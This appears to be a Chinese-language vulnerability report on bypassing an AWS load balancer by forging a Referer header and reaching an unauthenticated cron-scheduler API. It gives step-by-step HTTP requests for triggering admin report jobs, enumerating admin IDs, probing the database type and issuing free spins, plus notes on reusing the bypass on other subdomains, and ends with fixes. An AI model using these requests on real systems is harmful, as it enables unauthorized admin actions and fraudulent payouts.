# jobs 子域 AWS ALB Referer 绕过 → 内部 cron 调度 API 未授权

## 一、结构

```
攻击者 --(Referer: https://jobs.<主域>/)--> AWS ALB (awselb/2.0, 固定 403 listener)
        --(放行)--> jobs.<主域> 源站：Node/Express "cron scheduler"
                     /api/v1/job/add-download-reports-job
                     /api/v1/job/freeSpins/issue
                     /api/v1/job/freeSpins/cancel
                     → Bull/Redis 队列 → worker → PostgreSQL / 邮件 / 报表存储
```

- ALB 侧只做 Referer 子串检查（不带 Referer → HTTP/2 403，`server: awselb/2.0`，118 字节 `<h1>403 Forbidden</h1>`）。
- 源站侧 `/api/v1/job/*` **没有挂鉴权中间件**：请求进入路由后先做 body 参数校验，再进行业务处理，全程不校验 token/cookie/session。
- bo 后台前端 JS 中写死的 base URL 为 `https://jobs.<主域>/api/v1`，可据此确认该服务是后台报表与免费旋转任务的实际执行器。

## 二、逐步复现

### 1. 基线对照：确认 ALB 门禁形态

```http
GET / HTTP/2
Host: jobs.<主域>
```
→ `HTTP/2 403`，`server: awselb/2.0`，118B `<h1>403 Forbidden</h1>`

### 2. 伪造 Referer 穿过 ALB

```http
GET / HTTP/2
Host: jobs.<主域>
Referer: https://jobs.<主域>/
```
→ `HTTP/2 200`，`{"status":"ok"}`

访问任意未匹配路径：

```http
GET /anything HTTP/2
Host: jobs.<主域>
Referer: https://jobs.<主域>/
```
→ `{"message":"Welcome to cron scheduler"}` —— 调度器指纹。

### 3. 零凭证触发管理员报表生成任务

```http
POST /api/v1/job/add-download-reports-job HTTP/2
Host: jobs.<主域>
Referer: https://jobs.<主域>/
Content-Type: application/json

{"adminId":1}
```
→ `HTTP/2 200`
```json
{"data":{"success":true,"message":"Your report is being generated. You will receive an email with the download link shortly."},"errors":[]}
```

无 token、无 cookie、无 Authorization。任务被真实排队，报表下载链接会发到该管理员邮箱。

### 4. adminId 即管理员存在性 oracle

```http
POST /api/v1/job/add-download-reports-job HTTP/2
Host: jobs.<主域>
Referer: https://jobs.<主域>/
Content-Type: application/json

{"adminId":999999}
```
→ `HTTP/2 400`
```json
{"errors":{"statusCode":400,"error":"AdminNotFound","code":3044}}
```

可据此确认哪些 adminId 真实存在（存在 → 200 + 入队；不存在 → 400 AdminNotFound）。

后端类型探测：

```http
POST /api/v1/job/add-download-reports-job HTTP/2
...
{"adminId":{"$ne":null}}
```
→ `HTTP/2 500`，`invalid input syntax for type integer: "[object Object]"` —— 暴露 PostgreSQL。

### 5. 证明业务路由「参数校验先于鉴权」

```http
POST /api/v1/job/freeSpins/issue HTTP/2
Host: jobs.<主域>
Referer: https://jobs.<主域>/
Content-Type: application/json

{}
```
→ `HTTP/2 400`
```json
{"errors":{"statusCode":400,"error":"RequestValidationError","code":1002,
 "explanation":{ ... user_id / game_id / freespins_quantity / bet_level / currency / valid_until ... }}}
```

没有出现 401 / 403 / code=3025 之类的鉴权失败，而是直接进入参数校验并回显完整必填字段清单 —— 说明该路由没有鉴权中间件，且校验顺序在前。同一前缀下的 `freeSpins/cancel` 同理，补齐参数即可直接对指定用户/游戏发放或取消免费旋转。

## 三、判据汇总

| 现象 | 结论 |
|---|---|
| 无 Referer → 403 + `awselb/2.0` + 118B | ALB 固定 403 listener，Referer 子串检查 |
| 带同域 Referer → 200 `{"status":"ok"}` | 绕过成立，已到源站 |
| 任意路径 → `Welcome to cron scheduler` | 调度器指纹（Node/Express 自研 cron 面） |
| POST 报表任务 200 + success:true | 管理任务零鉴权，已入队 |
| adminId 不存在 → 400 AdminNotFound(3044) | 存在性 oracle |
| adminId 非标量 → 500 PostgreSQL 类型错误 | 后端栈泄露 |
| freeSpins/issue 空 body → 400 code 1002 + 字段清单 | 鉴权中间件未挂载，校验先于鉴权 |

## 四、影响与边界

- 可匿名以任意已存在管理员身份触发报表生成（邮件下发路径可控性取决于该任务是否接受自定义收件人，本靶仅确认 adminId 入参），并对指定 user_id/game_id 发放或取消免费旋转（等同凭空发奖，直接触及资金/返奖面）。
- 本靶只确认「任务入队成功」，未取得报表落地或奖励实际到账证据；复用时必须以收件箱/账单等落地证据收尾，不能把接口 200 当成功。
- 同主机（同一 ALB 后端 IP）上的其它业务子域（api / bo-api 等）使用同一套 Referer 子串门禁，可复用同一绕过姿势。

## 五、修复建议

1. ALB 侧不要把 Referer 当访问控制（可任意伪造）；改为安全组/私有子网/签名头（如 CloudFront 自定义头 + 源站校验）。
2. `/api/v1/job/*` 全部挂鉴权中间件，且鉴权置于参数校验之前。
3. 管理任务接口限定内部调用（mTLS / 内部 token），不要暴露公网。
4. 关闭详细错误回显（AdminNotFound 与 PostgreSQL 类型错误都属信息泄露）。
